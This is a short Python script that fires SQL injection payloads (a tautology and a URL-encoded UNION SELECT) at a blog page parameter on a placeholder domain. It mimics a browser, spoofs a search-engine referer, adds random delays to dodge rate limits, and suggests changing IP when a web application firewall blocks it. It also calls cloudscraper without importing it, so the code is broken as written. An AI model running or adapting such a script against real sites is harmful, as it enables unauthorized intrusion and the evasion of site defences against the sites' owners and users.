import requests
import time
import random
 
# Setup a persistent session to handle cookies automatically
session = cloudscraper.create_scraper()
 
# Mimic a high-quality browser header
headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Referer': 'https://www.google.com/', # Makes it look like it came from a search engine
    'Connection': 'keep-alive',
}
 
target_url = "https://www.domain.com/blog"
 
# Payload Obfuscation (Manual Tampering)
# URL encoding or hex
payloads = [
    "413c6850_page=2' OR 1=1--",
    "413c6850_page=2%27%20UNION%20SELECT%20NULL%2C%20NULL--",
]
 
def test_vulnerability():
    try:
        for p in payloads:
            print(f"[*] Testing payload: {p}")
            
            # Random delay to avoid rate-limiting
            time.sleep(random.uniform(1.5, 3.0))
            
            # Sending the request
            response = session.get(target_url, params=p, headers=headers, timeout=10)
            
            if response.status_code == 200:
                print(f"[+] Success! Response length: {len(response.text)}")
                # Checking if payload changed the page content
            elif response.status_code == 403:
                print("[-] Blocked by WAF (403 Forbidden). Try a different IP or more delay.")
            else:
                print(f"[!] Received status code: {response.status_code}")
 
    except Exception as e:
        print(f"[!] Error: {e}")
 
if __name__ == "__main__":
    test_vulnerability()